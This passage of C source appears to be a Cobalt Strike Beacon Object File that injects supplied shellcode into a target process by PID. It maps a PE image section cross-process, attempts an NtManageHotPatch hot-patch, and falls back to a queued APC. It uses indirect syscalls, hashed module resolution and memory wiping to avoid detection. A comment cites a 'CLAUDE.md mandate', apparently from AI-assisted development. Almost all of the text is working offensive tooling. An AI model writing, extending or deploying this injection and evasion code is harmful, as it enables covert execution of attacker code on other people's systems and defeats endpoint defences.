        (ULONG_PTR)0,              /* ApcRoutine */
        (ULONG_PTR)0,              /* ApcContext */
        &iosb,
        pe_buf,
        (ULONG_PTR)pe_sz,
        (ULONG_PTR)0,              /* ByteOffset */
        (ULONG_PTR)0);             /* Key */

    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e7", "0x%08x"), (unsigned)st);
        goto fail;
    }

    /* ---- 5. Create image section from temp file ----
     * SEC_IMAGE tells the kernel to parse this as a PE image.
     * The resulting section can be mapped into any process. */
    st = ISYSCALL7(&sc->cs,
        &hSection,
        (ULONG_PTR)HP_SECTION_ALL_ACCESS,
        (ULONG_PTR)0,              /* ObjectAttributes */
        (ULONG_PTR)0,              /* MaximumSize (use file) */
        (ULONG_PTR)HP_PAGE_EXECUTE_READ,
        (ULONG_PTR)HP_SEC_IMAGE,
        hFile);

    if (!NT_SUCCESS(st) || !hSection) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e8", "0x%08x"), (unsigned)st);
        goto fail;
    }

    /* ---- 6. Request temp file deletion and close handle ----
     * The image section still references the file, so the
     * FileDispositionInformation request fails with STATUS_CANNOT_DELETE
     * and the file remains on disk in C:\Windows\Temp. */
    {
        HP_FILE_DISPOSITION_INFO disp;
        disp.DeleteFile = TRUE;
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        ISYSCALL5(&sc->si,
            hFile, &iosb, &disp,
            (ULONG_PTR)sizeof(disp),
            (ULONG_PTR)HP_FileDispositionInformation);
    }
    ISYSCALL1(&sc->cl, hFile);
    hFile = NULL;

    /* ---- 7. Open target process ----
     * PROCESS_VM_OPERATION for NtMapViewOfSection cross-process mapping.
     * PROCESS_VM_READ for reading PEB (if needed).
     * PROCESS_QUERY_INFORMATION for NtGetNextThread. */
    bof_zero((volatile BYTE *)&cid, sizeof(cid));
    cid.UniqueProcess = (HANDLE)(ULONG_PTR)pid;

    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    st = ISYSCALL4(&sc->op,
        &hProcess,
        (ULONG_PTR)(HP_PROCESS_VM_OPERATION | HP_PROCESS_VM_READ |
                    HP_PROCESS_QUERY_INFO),
        &oa, &cid);

    if (!NT_SUCCESS(st) || !hProcess) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e9", "0x%08x"), (unsigned)st);
        goto fail;
    }

    /* ---- 8. Map section into target process ----
     * The kernel maps the patch PE image at a base address in the target.
     * Our shellcode resides at base + 0x1000 (.text section VA). */
    viewBase = NULL;
    viewSize = 0;

    st = ISYSCALL10(&sc->mv,
        hSection, hProcess,
        &viewBase,
        (ULONG_PTR)0,              /* ZeroBits */
        (ULONG_PTR)0,              /* CommitSize */
        (ULONG_PTR)0,              /* SectionOffset = NULL */
        &viewSize,
        (ULONG_PTR)1,              /* ViewUnmap */
        (ULONG_PTR)0,              /* AllocationType */
        (ULONG_PTR)HP_PAGE_EXECUTE_READ);

    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e10", "0x%08x"), (unsigned)st);
        goto fail;
    }

#ifdef VERBOSE
    BeaconPrintf(CALLBACK_OUTPUT, "mapped 0x%p sz=0x%llx",
                 viewBase, (unsigned long long)viewSize);
#endif

    /* ---- 9. Attempt the hot-patch via NtManageHotPatch class 7 ----
     * On build 26300 class 7 applies only a registered patch and only in
     * the calling process. This cross-process, unregistered call with a
     * short input buffer fails, so the prologue is not rewritten and the
     * code below takes the APC fallback. */
    {
        HP_APPLY_IMAGE_IN applyIn;
        bof_zero((volatile BYTE *)&applyIn, sizeof(applyIn));
        applyIn.ProcessHandle      = hProcess;
        applyIn.PatchSectionHandle = hSection;
        applyIn.Flags              = 1; /* bit 0 = ApplyReversePatches */

        st = ISYSCALL5(&sc->mhp,
            (ULONG_PTR)HP_CLASS_APPLY_IMAGE_PATCH,
            &applyIn,
            (ULONG_PTR)sizeof(applyIn),
            (ULONG_PTR)0,           /* OutputBuffer */
            (ULONG_PTR)0);          /* OutputBufferLength */

        hotpatch_ok = NT_SUCCESS(st);

#ifdef VERBOSE
        BeaconPrintf(CALLBACK_OUTPUT, "class7 st=0x%08x", (unsigned)st);
#endif
    }

    /* ---- 10. Find thread and trigger execution ----
     * NtGetNextThread enumerates threads in the target process.
     * We need THREAD_SET_CONTEXT for NtQueueApcThread. */
    st = ISYSCALL6(&sc->gnt,
        hProcess,
        (ULONG_PTR)0,              /* ThreadHandle = NULL (first) */
        (ULONG_PTR)HP_THREAD_SET_CONTEXT,
        (ULONG_PTR)0,              /* HandleAttributes */
        (ULONG_PTR)0,              /* Flags */
        &hThread);

    if (!NT_SUCCESS(st) || !hThread) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e12", "0x%08x"), (unsigned)st);
        goto fail;
    }

    /* Queue user APC to trigger shellcode execution. */
    {
        PVOID apc_fn;

        if (hotpatch_ok) {
            /* Hot-patch succeeded: the target function prologue now
             * contains a JMP to the shellcode in the mapped patch image.
             * The APC routine is the target function's VA (same in all
             * processes because ntdll is mapped at the same base). */
            apc_fn = target_fn;
        } else {
            /* Hot-patch class 7 failed: on build 26300 it applies only a
             * registered patch in the calling process, so this
             * cross-process, unregistered call is rejected. Fallback: the
             * shellcode is mapped at viewBase + 0x1000 (.text section).
             * Point the APC directly at the shellcode address. */
            apc_fn = (BYTE *)viewBase + HP_SECT_ALIGN;
        }

        st = ISYSCALL5(&sc->qa,
            hThread,
            apc_fn,
            (ULONG_PTR)0,          /* ApcArgument1 */
            (ULONG_PTR)0,          /* ApcArgument2 */
            (ULONG_PTR)0);         /* ApcArgument3 */

        if (!NT_SUCCESS(st)) {
            BeaconPrintf(CALLBACK_ERROR, EFMT("e13", "0x%08x"), (unsigned)st);
            goto fail;
        }
    }

    /* Alert the thread. The thread handle was opened with
     * THREAD_SET_CONTEXT only, not THREAD_ALERT (0x0004), so NtAlertThread
     * returns STATUS_ACCESS_DENIED and does not itself deliver the APC. A
     * queued user APC is delivered when the thread next enters an alertable
     * wait (SleepEx, MsgWaitForMultipleObjectsEx, etc.) or calls
     * NtTestAlert. */
    ISYSCALL1(&sc->at, hThread);

    if (hotpatch_ok)
        BeaconPrintf(CALLBACK_OUTPUT, "ok %u [hotpatch]", pid);
    else
        BeaconPrintf(CALLBACK_OUTPUT, "ok %u [apc-fallback]", pid);

    /* ---- Success cleanup ---- */
    ISYSCALL1(&sc->cl, hThread);  hThread  = NULL;
    ISYSCALL1(&sc->cl, hProcess); hProcess = NULL;
    ISYSCALL1(&sc->cl, hSection); hSection = NULL;

    bof_zero((volatile BYTE *)pe_buf, 0x2000u);
    g_api.pRtlFreeHeap(g_api.pGetProcessHeap(), 0, pe_buf);
    pe_buf = NULL;

    bof_zero((volatile BYTE *)&g_api, sizeof(g_api));
    return 1;

    /* ---- Error cleanup (cascading) ---- */
fail:
    if (hThread)  ISYSCALL1(&sc->cl, hThread);
    if (hProcess) ISYSCALL1(&sc->cl, hProcess);
    if (hSection) ISYSCALL1(&sc->cl, hSection);
    if (hFile) {
        /* Attempt to delete the temp file before closing. */
        HP_FILE_DISPOSITION_INFO disp;
        disp.DeleteFile = TRUE;
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        ISYSCALL5(&sc->si,
            hFile, &iosb, &disp,
            (ULONG_PTR)sizeof(disp),
            (ULONG_PTR)HP_FileDispositionInformation);
        ISYSCALL1(&sc->cl, hFile);
    }
    if (pe_buf) {
        bof_zero((volatile BYTE *)pe_buf, 0x2000u);
        g_api.pRtlFreeHeap(g_api.pGetProcessHeap(), 0, pe_buf);
    }
    bof_zero((volatile BYTE *)&g_api, sizeof(g_api));
    return 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
    /* Null-args guard (CLAUDE.md mandate).
     * COFFLoader passes go(NULL, 0) with no arguments. */
    if (!args || len < 8) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0;
        return;
    }

#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    {
    datap    parser;
    int      pid;
    char    *sc_data = NULL;
    int      sc_len  = 0;

    PVOID    ntdll  = NULL;
    PVOID    kb     = NULL;

    SC_TABLE sc;

    /* ---- Parse args ---- */
    BeaconDataParse(&parser, args, len);
    pid = BeaconDataInt(&parser);

    if (pid <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "bad pid");
        g_init = 0; return;
    }

    sc_data = BeaconDataExtract(&parser, &sc_len);
    if (!sc_data || sc_len <= 0 || (ULONG)sc_len > HP_MAX_SC) {
        BeaconPrintf(CALLBACK_ERROR, "bad sc");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---- */
    ntdll = resolve_module(H_NTDLL_DLL);
    kb    = resolve_module(H_KERNELBASE_DLL);
    if (!ntdll || !kb) {
        BeaconPrintf(CALLBACK_ERROR, "module resolve");
        g_init = 0; return;
    }

    /* ---- Resolve all APIs ---- */
    bof_zero((volatile BYTE *)&sc, sizeof(sc));
    if (!resolve_all(ntdll, kb, &sc)) {
        BeaconPrintf(CALLBACK_ERROR, "API resolve");
        g_init = 0; return;
    }

    /* ---- Execute hot-patch chain ---- */
    do_hotpatch(&sc, ntdll, (ULONG)pid,
                (const BYTE *)sc_data, (ULONG)sc_len);

    /* Zero syscall table to prevent memory residue scanning. */
    bof_zero((volatile BYTE *)&sc, sizeof(sc));

    g_init = 0;
    }
#endif /* _WIN64 */
}
